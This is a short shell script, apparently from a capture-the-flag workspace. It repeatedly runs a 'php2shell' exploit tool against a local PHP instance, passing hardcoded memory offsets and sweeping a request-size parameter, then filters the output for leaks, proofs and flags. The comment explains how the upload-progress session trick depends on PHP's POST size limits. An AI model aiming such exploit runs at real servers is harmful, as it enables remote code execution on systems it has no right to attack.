#!/bin/sh
# The instance publishes post_max_size=8M and upload_max_filesize=2M, so the
# producer request body (huge field + file + filler fields) must stay under the
# post_max_size ceiling or PHP discards the whole POST body and the upload-
# progress session variable is never registered. Sweep --huge-mb below 8.
cd ~/github-others/php2shell || exit 1
out=/home/lak/projects/nc3ctf/tmp/p2shuge.tsv
: > "$out"
for h in 1 2 3 4 5 6 7; do
  echo "## huge-mb=$h" >> "$out"
  SSL_CERT_FILE=/home/lak/projects/nc3ctf/tmp/pn/tls.crt timeout 240 python3 exploit.py \
    -u https://127.0.0.1:8444/index.php \
    --no-auto-offsets --zif-offset 0x59d8e0 --dtor-offset 0x7b2dd0 \
    --htdata-offset 0x6e0d8 --huge-mb "$h" --retries 2 --no-pre-rotate 2>&1 |
    grep -E 'dbg|chunk base|leak|FAILED|libphp|HTDATA|proof|FLAG|flag' |
    tail -8 >> "$out"
done
echo P2SHUGE-done >> "$out"
